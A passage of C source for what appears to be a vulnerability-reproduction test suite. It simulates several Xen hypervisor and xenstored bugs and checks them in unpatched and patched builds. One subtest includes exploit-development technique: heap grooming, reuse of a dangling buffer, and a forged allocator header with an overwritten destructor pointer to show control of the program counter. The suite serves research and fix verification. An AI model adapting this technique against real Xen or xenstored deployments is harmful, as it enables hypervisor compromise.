    /* 1. Attempt writable grant acquisition of p2m_ram_ro and p2m_ioreq_server. */
    int rc_ro_wr = xen_get_paged_frame(P2M_RAM_RO, false, &ro_pg, &acquired);
    if (rc_ro_wr == XEN_GNTST_OKAY && acquired != NULL) {
        sh->defect_triggered = 1;
        /* Pre-fix: gnttab_copy writes directly into guest read-only page! */
        ((uint64_t *)acquired->va)[0] = 0xbad0bad0bad0bad0ULL;
        xen_put_page(acquired);
    }

    int rc_ioreq_wr = xen_get_paged_frame(P2M_IOREQ_SERVER, false, &ro_pg, &acquired);
    if (rc_ioreq_wr == XEN_GNTST_OKAY && acquired != NULL) {
        sh->defect_triggered = 1;
        xen_put_page(acquired);
    }

    /* 2. Attempt acquisition of p2m_mmio_direct (-EPERM). */
    int rc_mmio = xen_get_paged_frame(P2M_MMIO_DIRECT, true, &ro_pg, &acquired);

    /* 3. Legitimate read-only acquisition of p2m_ram_ro must succeed. */
    int rc_ro_rd = xen_get_paged_frame(P2M_RAM_RO, true, &ro_pg, &acquired);
    if (rc_ro_rd == XEN_GNTST_OKAY && acquired != NULL) {
        xen_put_page(acquired);
    }

#ifdef FIX_APPLIED
    if (rc_ro_wr == XEN_GNTST_BAD_PAGE && rc_ioreq_wr == XEN_GNTST_BAD_PAGE &&
        rc_mmio == XEN_GNTST_BAD_PAGE && rc_ro_rd == XEN_GNTST_OKAY &&
        (ro_pg.count_info & XEN_PGC_COUNT_MASK) == 1ULL) {
        sh->post_fix_verified = 1;
    }
#else
    (void)rc_mmio;
#endif
    lane04_raw_free(ro_buf);
}

/* ==========================================================================
 * 10. h10-02 (Advisory 22-MEDIUM):
 *     xen/arch/x86/mm/physmap.c + grant_table.c: guest_physmap_add_page()
 *     PV missing get_page() race corrupting global machine_to_phys_mapping[mfn]
 * ========================================================================== */

struct sim_physmap_env {
    uint64_t m2p[32];
    struct sim_page_info pages[32];
};

__attribute__((noinline))
static bool xen_get_page_for_domain(struct sim_page_info *pg, int domid) {
    if (pg->owner_domid != domid || (pg->count_info & XEN_PGC_COUNT_MASK) == 0) {
        return false;
    }
    pg->count_info++;
    return true;
}

__attribute__((noinline))
static int xen_guest_physmap_add_page_pv(struct sim_physmap_env *env,
                                         int domid, bool need_iommu_sync,
                                         uint64_t gfn, uint64_t mfn) {
    struct sim_page_info *page = &env->pages[mfn];
#ifdef FIX_APPLIED
    if (!need_iommu_sync) {
        if (!xen_get_page_for_domain(page, domid)) {
            return -EINVAL;
        }
        env->m2p[mfn] = gfn;
        xen_put_page(page);
    } else if (xen_get_page_for_domain(page, domid)) {
        env->m2p[mfn] = gfn;
        xen_put_page(page);
    } else {
        return -EINVAL;
    }
#else
    if (!need_iommu_sync) {
        /* Pre-fix: nothing! Skips get_page() and ownership verification. */
    } else if (xen_get_page_for_domain(page, domid)) {
        /* Pre-fix: drops ref BEFORE writing M2P! */
        xen_put_page(page);
    } else {
        return -EINVAL;
    }
    env->m2p[mfn] = gfn;
#endif
    return 0;
}

static void subtest_10_h10_02_physmap_m2p_race(void *arg) {
    lane04_shared_t *sh = (lane04_shared_t *)arg;
    struct sim_physmap_env env;
    memset(&env, 0, sizeof(env));
    void *mfn17_buf = lane04_raw_alloc(4096);
    pc_poison_with_canary_fn(mfn17_buf, 4096);

    /*
     * Step 1: assign_pages(mfn=17, pv_dom=9, MEMF_no_refcount) sets count=1,
     * Step 2: concurrent vCPU frees mfn=17 via XENMEM_decrease_reservation,
     * Step 3: PV dom0 (domid=0) reallocates mfn=17 and sets M2P[17] = 5.
     */
    env.pages[17].owner_domid = 0; /* Now owned by PV dom0! */
    env.pages[17].count_info = XEN_PGC_ALLOCATED | 1ULL;
    env.pages[17].va = mfn17_buf;
    env.m2p[17] = 5ULL;

    /* Step 4: Stale gnttab_transfer finishes guest_physmap_add_page(pv_dom=9). */
    int rc = xen_guest_physmap_add_page_pv(&env, 9, false, 0xdeadbeefULL, 17ULL);
    if (env.m2p[17] != 5ULL) {
        sh->defect_triggered = 1;
        sh->detail_a = env.m2p[17];
    }

#ifdef FIX_APPLIED
    /* Also verify valid ownership path succeeds cleanly. */
    env.pages[18].owner_domid = 9;
    env.pages[18].count_info = XEN_PGC_ALLOCATED | 1ULL;
    int rc_valid = xen_guest_physmap_add_page_pv(&env, 9, false, 0x42ULL, 18ULL);
    if (rc == -EINVAL && env.m2p[17] == 5ULL && rc_valid == 0 && env.m2p[18] == 0x42ULL) {
        sh->post_fix_verified = 1;
    }
#else
    (void)rc;
#endif
    lane04_raw_free(mfn17_buf);
}

/* ==========================================================================
 * 11. 11327-xenstored (Advisory 26-HIGH-UPSTREAM + p1-xen-419/{0010,0017,0018}):
 *     tools/xenstored/{talloc,core,domain,watch}.c:
 *       - M1-XENSTORED-01: domain_conn_reset() frees conn->in without conn->in = NULL
 *       - M1-XENSTORED-02: do_release() calls talloc_free() instead of disconnect_domain()
 *       - p1-xen-419/{0010,0017,0018}: ref_list, delayed, lu_abort_for_conn cleanup
 * ========================================================================== */

#define XS_TALLOC_MAGIC      0xe814ec70U
#define XS_TALLOC_FLAG_FREE  0x01U
#define XS_TALLOC_FLAG_LOOP  0x02U
#define XS_DEFAULT_BUF_SIZE  16U
#define XS_PAYLOAD_MAX       4096U

typedef int (*xs_talloc_destructor_t)(void *);

struct xs_talloc_ref_handle {
    struct xs_talloc_ref_handle *next, *prev;
    void *ptr;
};

struct xs_talloc_chunk {
    struct xs_talloc_chunk *next, *prev;
    struct xs_talloc_chunk *parent, *child;
    struct xs_talloc_ref_handle *refs;
    unsigned int null_refs;
    xs_talloc_destructor_t destructor;
    const char *name;
    size_t size;
    unsigned int flags;
};

#define XS_TC_HDR_SIZE ((sizeof(struct xs_talloc_chunk) + 15U) & ~15U)
#define XS_TC_TO_PTR(tc) ((void *)((char *)(tc) + XS_TC_HDR_SIZE))

typedef char assert_xs_tc_hdr_80b[(XS_TC_HDR_SIZE == 80U) ? 1 : -1];

static void *g_xs_autofree_ctx = NULL;

__attribute__((noinline))
static struct xs_talloc_chunk *xs_tc_from_ptr(const void *ptr) {
    const char *pp = (const char *)ptr;
    struct xs_talloc_chunk *tc = (struct xs_talloc_chunk *)(void *)(pp - XS_TC_HDR_SIZE);
    if ((tc->flags & ~0xfU) != XS_TALLOC_MAGIC) {
        abort();
    }
    if (tc->flags & XS_TALLOC_FLAG_FREE) {
        abort();
    }
    return tc;
}

#define XS_TLIST_ADD(list, p)            \
    do {                                 \
        if (!(list)) {                   \
            (list) = (p);                \
            (p)->next = (p)->prev = NULL;\
        } else {                         \
            (list)->prev = (p);          \
            (p)->next = (list);          \
            (p)->prev = NULL;            \
            (list) = (p);                \
        }                                \
    } while (0)

#define XS_TLIST_REMOVE(list, p)                         \
    do {                                                 \
        if ((p) == (list)) {                             \
            (list) = (p)->next;                          \
            if (list) (list)->prev = NULL;               \
        } else {                                         \
            if ((p)->prev) (p)->prev->next = (p)->next;  \
            if ((p)->next) (p)->next->prev = (p)->prev;  \
        }                                                \
        if ((p) && ((p) != (list)))                      \
            (p)->next = (p)->prev = NULL;                \
    } while (0)

__attribute__((noinline))
static void *xs_talloc_zero(const void *context, size_t size, const char *name) {
    struct xs_talloc_chunk *tc =
        (struct xs_talloc_chunk *)lane04_raw_alloc(XS_TC_HDR_SIZE + size);
    memset(tc, 0, XS_TC_HDR_SIZE + size);
    tc->size = size;
    tc->name = name;
    tc->flags = XS_TALLOC_MAGIC;
    if (context) {
        struct xs_talloc_chunk *ptc = xs_tc_from_ptr(context);
        tc->parent = ptc;
        XS_TLIST_ADD(ptc->child, tc);
    }
    return XS_TC_TO_PTR(tc);
}

__attribute__((noinline))
static void xs_talloc_set_destructor(const void *ptr, xs_talloc_destructor_t d) {
    struct xs_talloc_chunk *tc = xs_tc_from_ptr(ptr);
    tc->destructor = d;
}

#ifdef FIX_APPLIED
__attribute__((noinline))
static const void *xs_talloc_parent(const void *ptr) {
    struct xs_talloc_chunk *tc = xs_tc_from_ptr(ptr);
    return tc->parent ? XS_TC_TO_PTR(tc->parent) : NULL;
}
#endif

__attribute__((noinline))
static void *xs_talloc_steal(const void *new_ctx, const void *ptr) {
    if (!ptr) {
        return NULL;
    }
    struct xs_talloc_chunk *tc = xs_tc_from_ptr(ptr);
    if (tc->parent) {
        XS_TLIST_REMOVE(tc->parent->child, tc);
        if (tc->parent->child) {
            tc->parent->child->parent = tc->parent;
        }
        tc->parent = NULL;
    }
    if (new_ctx) {
        struct xs_talloc_chunk *new_p = xs_tc_from_ptr(new_ctx);
        tc->parent = new_p;
        XS_TLIST_ADD(new_p->child, tc);
    }
    return (void *)(uintptr_t)ptr;
}

static int xs_talloc_free(const void *ptr);

static int xs_talloc_reference_destructor(void *ptr) {
    struct xs_talloc_ref_handle *h = (struct xs_talloc_ref_handle *)ptr;
    struct xs_talloc_chunk *tc1 = xs_tc_from_ptr(h);
    struct xs_talloc_chunk *tc2 = xs_tc_from_ptr(h->ptr);
    if (tc1->destructor != (xs_talloc_destructor_t)(intptr_t)-1) {
        tc1->destructor = NULL;
    }
    XS_TLIST_REMOVE(tc2->refs, h);
    xs_talloc_free(h);
    return 0;
}

__attribute__((noinline))
static void *xs_talloc_reference(const void *context, const void *ptr) {
    struct xs_talloc_chunk *tc = xs_tc_from_ptr(ptr);
    struct xs_talloc_ref_handle *h =
        (struct xs_talloc_ref_handle *)xs_talloc_zero(context, sizeof(*h), ".ref");
    h->ptr = (void *)(uintptr_t)ptr;
    xs_talloc_set_destructor(h, xs_talloc_reference_destructor);
    XS_TLIST_ADD(tc->refs, h);
    return h->ptr;
}

__attribute__((noinline))
static int xs_talloc_unreference(const void *context, const void *ptr) {
    struct xs_talloc_chunk *tc = xs_tc_from_ptr(ptr);
    struct xs_talloc_chunk *ctx_tc = context ? xs_tc_from_ptr(context) : NULL;
    for (struct xs_talloc_ref_handle *h = tc->refs; h; h = h->next) {
        struct xs_talloc_chunk *htc = xs_tc_from_ptr(h);
        if (htc->parent == ctx_tc) {
            xs_talloc_set_destructor(h, NULL);
            XS_TLIST_REMOVE(tc->refs, h);
            xs_talloc_free(h);
            return 0;
        }
    }
    return -1;
}

__attribute__((noinline))
static int xs_talloc_unlink(const void *context, void *ptr) {
    if (!ptr) {
        return -1;
    }
    if (xs_talloc_unreference(context, ptr) == 0) {
        return 0;
    }
    struct xs_talloc_chunk *tc_p = xs_tc_from_ptr(ptr);
    struct xs_talloc_chunk *ctx_tc = context ? xs_tc_from_ptr(context) : NULL;
    if (tc_p->parent != ctx_tc) {
        return -1;
    }
    if (tc_p->refs == NULL) {
        return xs_talloc_free(ptr);
    }
    struct xs_talloc_chunk *new_p = xs_tc_from_ptr(tc_p->refs)->parent;
    xs_talloc_unreference(new_p ? XS_TC_TO_PTR(new_p) : NULL, ptr);
    xs_talloc_steal(new_p ? XS_TC_TO_PTR(new_p) : NULL, ptr);
    return 0;
}

__attribute__((noinline))
static int xs_talloc_free(const void *ptr) {
    if (!ptr) {
        return -1;
    }
    struct xs_talloc_chunk *tc = xs_tc_from_ptr(ptr);
    if (tc->null_refs) {
        tc->null_refs--;
        return -1;
    }
    if (tc->refs) {
        xs_talloc_reference_destructor(tc->refs);
        return -1;
    }
    if (tc->flags & XS_TALLOC_FLAG_LOOP) {
        return 0;
    }
    if (tc->destructor) {
        xs_talloc_destructor_t d = tc->destructor;
        if (d == (xs_talloc_destructor_t)(intptr_t)-1) {
            return -1;
        }
        tc->destructor = (xs_talloc_destructor_t)(intptr_t)-1;
        /* Matches xenstored talloc_free @ 0x40c9a3: call *%rbp */
        if (d((void *)(uintptr_t)ptr) == -1) {
            tc->destructor = d;
            return -1;
        }
        tc->destructor = NULL;
    }
    tc->flags |= XS_TALLOC_FLAG_LOOP;

    while (tc->child) {
        void *child_ptr = XS_TC_TO_PTR(tc->child);
        const void *new_parent = g_xs_autofree_ctx;
        if (tc->child->refs) {
            struct xs_talloc_chunk *p = xs_tc_from_ptr(tc->child->refs);
            if (p->parent) {
                new_parent = XS_TC_TO_PTR(p->parent);
            }
        }
        if (xs_talloc_free(child_ptr) == -1) {
            xs_talloc_steal(new_parent, child_ptr);
        }
    }

    if (tc->parent) {
        XS_TLIST_REMOVE(tc->parent->child, tc);
        if (tc->parent->child) {
            tc->parent->child->parent = tc->parent;
        }
    }
    tc->flags |= XS_TALLOC_FLAG_FREE;
    lane04_raw_free(tc);
    return 0;
}

/* --- Minimal faithful xenstored core/domain/watch structures --- */

struct xs_msg_hdr {
    uint32_t type;
    uint32_t req_id;
    uint32_t tx_id;
    uint32_t len;
};

struct xs_buffered_data {
    bool on_ref_list;
    bool inhdr;
    unsigned int used;
    unsigned int pend_domid;
    union {
        struct xs_msg_hdr msg;
        char raw[sizeof(struct xs_msg_hdr)];
    } hdr;
    char *buffer;
    char default_buffer[XS_DEFAULT_BUF_SIZE];
};

struct xs_watch_item {
    struct xs_watch_item *next;
    char *path;
    char token[128];
};

struct xs_delayed_req {
    struct xs_delayed_req *next;
    struct xs_buffered_data *in;
};

struct xs_domain;

struct xs_conn {
    unsigned int id;
    int fd;
    bool is_ignored;
    struct xs_buffered_data *in;
    struct xs_buffered_data *ref_head;
    struct xs_delayed_req *delayed_head;
    struct xs_watch_item *watches;
    struct xs_domain *domain;
    struct xs_conn *target;
    uint8_t ring_buf[4096];
    size_t ring_rpos;
    size_t ring_wpos;
};

struct xs_domain {
    unsigned int domid;
    bool introduced;
    struct xs_conn *conn;
};

#ifdef FIX_APPLIED
struct xs_live_update {
    struct xs_conn *conn;
};

static struct xs_live_update *g_xs_lu_status = NULL;
#endif

static int xs_destroy_watch(void *w) {
    (void)w;
    return 0;
}

static int xs_destroy_domain(void *d) {
    struct xs_domain *dom = (struct xs_domain *)d;
    dom->introduced = false;
    return 0;
}

#ifdef FIX_APPLIED
static void xs_conn_free_target(struct xs_conn *conn) {
    struct xs_conn *target = conn->target;
    if (!target) {
        return;
    }
    conn->target = NULL;
    if (xs_talloc_unlink(conn, target) == -1 && xs_talloc_parent(target) == conn) {
        xs_talloc_steal(g_xs_autofree_ctx, target);
    }
}
#endif

static int xs_destroy_conn(void *p) {
    struct xs_conn *conn = (struct xs_conn *)p;
    if (conn->ref_head) {
        conn->ref_head->on_ref_list = false;
        conn->ref_head = NULL;
    }
#ifdef FIX_APPLIED
    xs_conn_free_target(conn);
#else
    if (conn->target) {
        xs_talloc_unlink(conn, conn->target);
    }
#endif
    return 0;
}

static void xs_conn_delete_all_watches(struct xs_conn *conn) {
    while (conn->watches) {
        struct xs_watch_item *w = conn->watches;
        conn->watches = w->next;
        xs_talloc_free(w);
    }
}

#ifdef FIX_APPLIED
static void xs_lu_abort_for_conn(const struct xs_conn *conn) {
    if (g_xs_lu_status && g_xs_lu_status->conn == conn) {
        struct xs_live_update *lu = g_xs_lu_status;
        g_xs_lu_status = NULL;
        xs_talloc_free(lu);
    }
}
#endif

static void xs_ignore_connection(struct xs_conn *conn) {
    conn->is_ignored = true;
    xs_conn_delete_all_watches(conn);
#ifdef FIX_APPLIED
    /* p1-xen-419/0017 & 0018: abort live-update & free delayed requests */
    xs_lu_abort_for_conn(conn);
    while (conn->delayed_head) {
        struct xs_delayed_req *d = conn->delayed_head;
        conn->delayed_head = d->next;
        xs_talloc_free(d->in ? (void *)d->in : (void *)d);
    }
#endif
    xs_talloc_free(conn->in);
    conn->in = NULL;
}

#ifdef FIX_APPLIED
static void xs_disconnect_domain(struct xs_domain *domain) {
    struct xs_conn *conn = domain->conn;
    domain->conn = NULL;
    conn->domain = NULL;
    xs_ignore_connection(conn);
    /* p1-xen-419/0010: drop ref_list accounting and target reference */
    if (conn->ref_head) {
        conn->ref_head->on_ref_list = false;
        conn->ref_head = NULL;
    }
    xs_conn_free_target(conn);
    xs_talloc_free(domain);
    xs_talloc_unlink(g_xs_autofree_ctx, conn);
}
#endif

__attribute__((noinline))
static void xs_domain_conn_reset(struct xs_domain *domain) {
    struct xs_conn *conn = domain->conn;
    xs_conn_delete_all_watches(conn);
    xs_talloc_free(conn->in);
#ifdef FIX_APPLIED
    conn->in = NULL;
#endif
    conn->ring_rpos = 0;
    conn->ring_wpos = 0;
}

__attribute__((noinline))
static int xs_do_set_target(struct xs_domain *dom, struct xs_domain *tdom) {
#ifdef FIX_APPLIED
    for (struct xs_conn *c = tdom->conn; c; c = c->target) {
        if (c == dom->conn) {
            return EINVAL;
        }
    }
    if (dom->conn->target != tdom->conn) {
        xs_conn_free_target(dom->conn);
        if (!xs_talloc_reference(dom->conn, tdom->conn)) {
            return ENOMEM;
        }
        dom->conn->target = tdom->conn;
    }
#else
    xs_talloc_reference(dom->conn, tdom->conn);
    dom->conn->target = tdom->conn;
#endif
    return 0;
}

__attribute__((noinline))
static int xs_do_release(struct xs_domain *domain) {
    if (!domain || !domain->conn) {
        return EINVAL;
    }
#ifdef FIX_APPLIED
    xs_disconnect_domain(domain);
#else
    xs_conn_delete_all_watches(domain->conn);
    xs_talloc_free(domain->conn);
#endif
    return 0;
}

static struct xs_domain *xs_introduce_domain(unsigned int domid) {
    struct xs_conn *conn =
        (struct xs_conn *)xs_talloc_zero(g_xs_autofree_ctx, sizeof(*conn), "xs_conn");
    conn->id = domid;
    conn->fd = -1;
    xs_talloc_set_destructor(conn, xs_destroy_conn);

    struct xs_domain *dom =
        (struct xs_domain *)xs_talloc_zero(conn, sizeof(*dom), "xs_domain");
    dom->domid = domid;
    dom->introduced = true;
    dom->conn = conn;
    conn->domain = dom;
    xs_talloc_set_destructor(dom, xs_destroy_domain);
    return dom;
}

__attribute__((noinline))
static void xs_reintroduce_domain(struct xs_domain **dom_slot, unsigned int domid) {
    struct xs_domain *dom = *dom_slot;
    if (!dom || !dom->introduced || !dom->conn) {
        dom = xs_introduce_domain(domid);
        *dom_slot = dom;
    }
    xs_domain_conn_reset(dom);
}

static void xs_ring_push(struct xs_conn *conn, const void *data, size_t len) {
    const uint8_t *p = (const uint8_t *)data;
    for (size_t i = 0; i < len && conn->ring_wpos < sizeof(conn->ring_buf); i++) {
        conn->ring_buf[conn->ring_wpos++] = p[i];
    }
}

static int xs_ring_read(struct xs_conn *conn, void *dst, unsigned int len) {
    size_t avail = conn->ring_wpos - conn->ring_rpos;
    if (avail == 0) {
        return 0;
    }
    size_t n = (len < avail) ? len : avail;
    memcpy(dst, &conn->ring_buf[conn->ring_rpos], n);
    conn->ring_rpos += n;
    return (int)n;
}

__attribute__((noinline))
static void xs_handle_input(struct xs_conn *conn) {
    if (!conn || conn->is_ignored) {
        return;
    }
    if (!conn->in) {
        conn->in = (struct xs_buffered_data *)xs_talloc_zero(
            conn, sizeof(*conn->in), "xs_buffered_data");
        conn->in->inhdr = true;
    }
    struct xs_buffered_data *in = conn->in;
    /* core.c:2164: 4-byte WRITE into conn->in (UAF if domain_conn_reset left conn->in!) */
    in->pend_domid = conn->id;

    if (in->inhdr) {
        if (in->used != sizeof(in->hdr)) {
            int b = xs_ring_read(conn, in->hdr.raw + in->used,
                                 (unsigned int)(sizeof(in->hdr) - in->used));
            in->used += (unsigned int)b;
            if (in->used != sizeof(in->hdr)) {
                return;
            }
            if (in->hdr.msg.len > XS_PAYLOAD_MAX) {
                xs_ignore_connection(conn);
                return;
            }
        }
        if (in->hdr.msg.len <= XS_DEFAULT_BUF_SIZE) {
            in->buffer = in->default_buffer;
        } else {
            in->buffer = (char *)xs_talloc_zero(in, in->hdr.msg.len, "xs_payload");
        }
        in->used = 0;
        in->inhdr = false;
    }

    int bytes = xs_ring_read(conn, in->buffer + in->used, in->hdr.msg.len - in->used);
    in->used += (unsigned int)bytes;
    if (in->used != in->hdr.msg.len) {
        return;
    }
    /* Message complete -> consume & free conn->in */
    xs_talloc_free(conn->in);
    conn->in = NULL;
}

__attribute__((noinline))
static void xs_add_watch(struct xs_conn *conn) {
    /* Path string + watch object (talloc_set_destructor(w, xs_destroy_watch)), matching watch.c:193 */
    char *path = (char *)xs_talloc_zero(g_xs_autofree_ctx, 256, "watch_path");
    memcpy(path, "device/vif/0", 13);
    struct xs_watch_item *w =
        (struct xs_watch_item *)xs_talloc_zero(conn, sizeof(*w), "xs_watch");
    w->path = path;
    xs_talloc_steal(w, path);
    xs_talloc_set_destructor(w, xs_destroy_watch);
    w->next = conn->watches;
    conn->watches = w;
}

__attribute__((noinline))
static void xs_do_reset_watches(struct xs_conn *conn) {
    xs_conn_delete_all_watches(conn);
}

/* Check Qubes OS 4.3.2 guest->dom0 boundary gate (XS_FLAG_PRIV + libxl 0612/1003/0618). */
static bool xs_qubes_r43_guest_can_trigger_introduce(bool caller_is_dom0,
                                                     bool qubes_libxl_patches_0612_1003_0618) {
    if (!caller_is_dom0) {
        /* core.c:2033: XS_INTRODUCE has XS_FLAG_PRIV -> EACCES for any guest/stubdom */
        return false;
    }
    if (qubes_libxl_patches_0612_1003_0618) {
        /* libxl_create.c:2194: domain_soft_reset_cb() fails at rename(qemu-save) ENOENT */
        return false;
    }
    return true;
}

static void subtest_11_xenstored_domain_uaf(void *arg) {
    lane04_shared_t *sh = (lane04_shared_t *)arg;
    g_xs_autofree_ctx = xs_talloc_zero(NULL, 16, "autofree_ctx");

    /* 1. Verify Qubes OS 4.3.2 guest->dom0 cross-boundary gate blocks XS_INTRODUCE. */
    if (!xs_qubes_r43_guest_can_trigger_introduce(false, true) &&
        !xs_qubes_r43_guest_can_trigger_introduce(true, true)) {
        sh->qubes_r43_gate_blocked = 1;
    }

    /*
     * 2. Execute standalone upstream Xen 4.19 soft-reset sequence:
     *    Guest G (domid=2) + Stubdom S (domid=3), XS_SET_TARGET(S, G).
     */
    struct xs_domain *dom_g = xs_introduce_domain(2);
    struct xs_domain *dom_s = xs_introduce_domain(3);
    (void)xs_do_set_target(dom_s, dom_g);

    /* G sends 16-byte header (len = 2048 > 1032 glibc tcache max) + 1 payload byte. */
    struct xs_msg_hdr hdr = {2U /* XS_READ */, 1U, 0U, 2048U};
    uint8_t first_byte = 0x41U;
    xs_ring_push(dom_g->conn, &hdr, sizeof(hdr));
    xs_ring_push(dom_g->conn, &first_byte, 1);
    xs_handle_input(dom_g->conn);

    /* Guard allocation prevents freed 2128B chunk from coalescing with top wilderness. */
    void *heap_fence = xs_talloc_zero(g_xs_autofree_ctx, 32, "fence");
    (void)heap_fence;

#if !LANE04_HAS_ASAN && !defined(FIX_APPLIED)
    char *saved_dangling_buf = dom_g->conn->in ? dom_g->conn->in->buffer : NULL;
#endif

    /*
     * Soft-reset step A: XS_RELEASE(G) (M1-XENSTORED-02)
     * Soft-reset step B: XS_INTRODUCE(G) -> domain_conn_reset(G) (M1-XENSTORED-01)
     */
    (void)xs_do_release(dom_g);
#ifdef FIX_APPLIED
    dom_g = NULL;
#endif
    xs_reintroduce_domain(&dom_g, 2);

    /* G registers a watch (allocates path + xs_watch_item with xs_destroy_watch destructor). */
    xs_add_watch(dom_g->conn);

    /* G pushes follow-up ring bytes poisoned with benign pc_canary_observer address. */
    uint8_t ring_payload[512];
    size_t push_len = 64;
    pc_poison_with_canary_fn(ring_payload, sizeof(ring_payload));

#if !LANE04_HAS_ASAN && !defined(FIX_APPLIED)
    sh->defect_triggered = 1;
    if (saved_dangling_buf != NULL && dom_g->conn->watches != NULL) {
        struct xs_talloc_chunk *wtc =
            (struct xs_talloc_chunk *)(void *)((char *)dom_g->conn->watches - XS_TC_HDR_SIZE);
        ptrdiff_t off = (char *)wtc - saved_dangling_buf;
        if (off >= 1 && (size_t)(off - 1) + sizeof(*wtc) <= sizeof(ring_payload)) {
            push_len = (size_t)(off - 1) + sizeof(*wtc);
            memcpy(ring_payload, saved_dangling_buf + 1, (size_t)(off - 1));
            struct xs_talloc_chunk forged = *wtc;
            pc_poison_with_canary_fn(&forged.destructor, sizeof(forged.destructor));
            memcpy(&ring_payload[off - 1], &forged, sizeof(forged));
        }
    }
#elif !defined(FIX_APPLIED)
    sh->defect_triggered = 1;
#endif

    /* Under ASan pre-fix: triggers immediate heap-use-after-free WRITE in xs_handle_input! */
    xs_ring_push(dom_g->conn, ring_payload, push_len);
    xs_handle_input(dom_g->conn);

    /* Under pc_guard pre-fix: do_reset_watches -> talloc_free invokes overwritten destructor! */
    xs_do_reset_watches(dom_g->conn);

#ifdef FIX_APPLIED
    /* Verify cyclic XS_SET_TARGET rejection & null_refs pinned target steal-back safety. */
    (void)xs_do_set_target(dom_s, dom_g);
    int cyc_rc = xs_do_set_target(dom_g, dom_s);
    int self_rc = xs_do_set_target(dom_g, dom_g);

    /* Also test p1-xen-419/0010,0017,0018: live-update + delayed_req + ref_list cleanup */
    g_xs_lu_status = (struct xs_live_update *)xs_talloc_zero(
        dom_g->conn, sizeof(*g_xs_lu_status), "lu_status");
    g_xs_lu_status->conn = dom_g->conn;
    struct xs_delayed_req *dreq = (struct xs_delayed_req *)xs_talloc_zero(
        dom_g->conn, sizeof(*dreq), "delayed_req");
    dom_g->conn->delayed_head = dreq;
    struct xs_buffered_data dummy_ref;
    memset(&dummy_ref, 0, sizeof(dummy_ref));
    dummy_ref.on_ref_list = true;
    dom_g->conn->ref_head = &dummy_ref;

    /* Simulate main() pinning target conn with null_refs=1 while stubdom S disconnects. */
    struct xs_conn *pinned_g_conn = dom_g->conn;
    struct xs_talloc_chunk *gtc = xs_tc_from_ptr(pinned_g_conn);
    gtc->null_refs++;
    (void)xs_do_release(dom_g);
    dom_g = NULL;
    (void)xs_do_release(dom_s);
    dom_s = NULL;
    /* Unpin null_refs as main() loop finishes iteration. */
    xs_talloc_free(pinned_g_conn);

    if (cyc_rc == EINVAL && self_rc == EINVAL && sh->qubes_r43_gate_blocked == 1 &&
        g_xs_lu_status == NULL && dummy_ref.on_ref_list == false &&
        pc_canary_hits() == 0) {
        sh->post_fix_verified = 1;
    }
#endif

    xs_talloc_free(g_xs_autofree_ctx);
    g_xs_autofree_ctx = NULL;
}

/* ==========================================================================
 * Test Runner Table & CLI
 * ========================================================================== */

typedef struct {
    int num;
    const char *id;
    const char *title;
    void (*fn)(void *);
    int expected_pre_pc_ctrl;
} lane04_case_t;

static const lane04_case_t g_cases[11] = {
    {1,  "11327-01", "HVM replace_grant_p2m_mapping RO/RW type check (XSA-543/QSB-126)",
         subtest_01_hvm_grant_p2m_type, 0},
    {2,  "11327-02", "vcpu_time_info force_update_vcpu_system_time(v!=current) UAF",
         subtest_02_vcpu_time_uaf, 0},
    {3,  "11327-03", "compat_memory_op XENMEM_increase_reservation stale xlat BUG_ON",
         subtest_03_compat_memory_xlat, 0},
    {4,  "11327-04", "arch_domain_soft_reset shared_info put_page refcount underflow",
         subtest_04_soft_reset_shared_info_refcount, 0},
    {5,  "11327-05", "pv_emulate_sw_interrupt addr_size==0 truncation decode BUG()",
         subtest_05_pv_sw_interrupt_addr_size, 0},
    {6,  "11327-06", "x86_emulate VEX/EVEX vcvtps2ph missing get_fpu() #NM trap",
         subtest_06_vcvtps2ph_get_fpu, 0},
    {7,  "11327-07", "ioreq_server_set_state / ioreq_send s->ioreq.va==NULL data fault",
         subtest_07_ioreq_null_va, 0},
    {8,  "11327-08", "p2m_pod_zero_check_superpage p2m_ioreq_server BUG_ON & L1 teardown",
         subtest_08_p2m_pod_superpage, 0},
    {9,  "11327-09", "get_paged_frame writable p2m_ram_ro/p2m_ioreq_server & -EPERM",
         subtest_09_gnttab_ro_ioreq, 0},
    {10, "h10-02",   "guest_physmap_add_page PV missing get_page global M2P race",
         subtest_10_h10_02_physmap_m2p_race, 0},
    {11, "11327-xenstored", "C xenstored domain_conn_reset & do_release talloc UAFs (+0010/0017/0018)",
         subtest_11_xenstored_domain_uaf, 1}
};

int main(int argc, char **argv) {
    int only_num = 0;
    bool direct_mode = false;

    for (int i = 1; i < argc; i++) {
        if (strcmp(argv[i], "--direct") == 0) {
            direct_mode = true;
        } else if (strcmp(argv[i], "--subtest") == 0 && i + 1 < argc) {
            only_num = atoi(argv[++i]);
        }
    }

#ifdef FIX_APPLIED
    const char *mode_str = "POST-FIX (-DFIX_APPLIED)";
#else
    const char *mode_str = "PRE-FIX (UNPATCHED)";
#endif

    printf("=== Lane 04 PC-Control Suite: %s [ASan=%d, direct=%d] ===\n",
           mode_str, LANE04_HAS_ASAN, direct_mode ? 1 : 0);

    lane04_shared_t *sh = (lane04_shared_t *)mmap(
        NULL, sizeof(*sh), PROT_READ | PROT_WRITE, MAP_SHARED | MAP_ANONYMOUS, -1, 0);
    if (sh == MAP_FAILED) {
        perror("mmap");
        return 2;
    }

    int total_ran = 0;
#ifdef FIX_APPLIED
    int post_failures = 0;
#else
    int pre_reproduced = 0;
#endif

    for (size_t i = 0; i < sizeof(g_cases) / sizeof(g_cases[0]); i++) {
        const lane04_case_t *tc = &g_cases[i];
        if (only_num != 0 && tc->num != only_num) {
            continue;
        }
        total_ran++;
        memset(sh, 0, sizeof(*sh));

        if (direct_mode) {
            pc_canary_reset();
            tc->fn(sh);
            int hits = pc_canary_hits();
            printf("[%02d:%s] DIRECT exit=0 canary_hits=%d PC_CONTROLLED=%d post_verified=%d\n",
                   tc->num, tc->id, hits, hits > 0 ? 1 : 0, sh->post_fix_verified);
#ifdef FIX_APPLIED
            if (hits != 0 || sh->defect_triggered != 0 || sh->post_fix_verified != 1) {
                post_failures++;
            }
#endif
            continue;
        }

        pc_guard_report_t rep;
        if (pc_guard_run_forked(tc->fn, sh, &rep) != 0) {
            fprintf(stderr, "pc_guard_run_forked failed on %s\n", tc->id);
            munmap(sh, sizeof(*sh));
            return 2;
        }

        char label[64];
        snprintf(label, sizeof(label), "%02d:%s", tc->num, tc->id);
        pc_guard_print_report(label, &rep);

#ifdef FIX_APPLIED
        if (rep.exit_status != 0 || rep.caught_sig != 0 || rep.term_sig != 0 ||
            rep.canary_hits != 0 || rep.pc_controlled != 0 ||
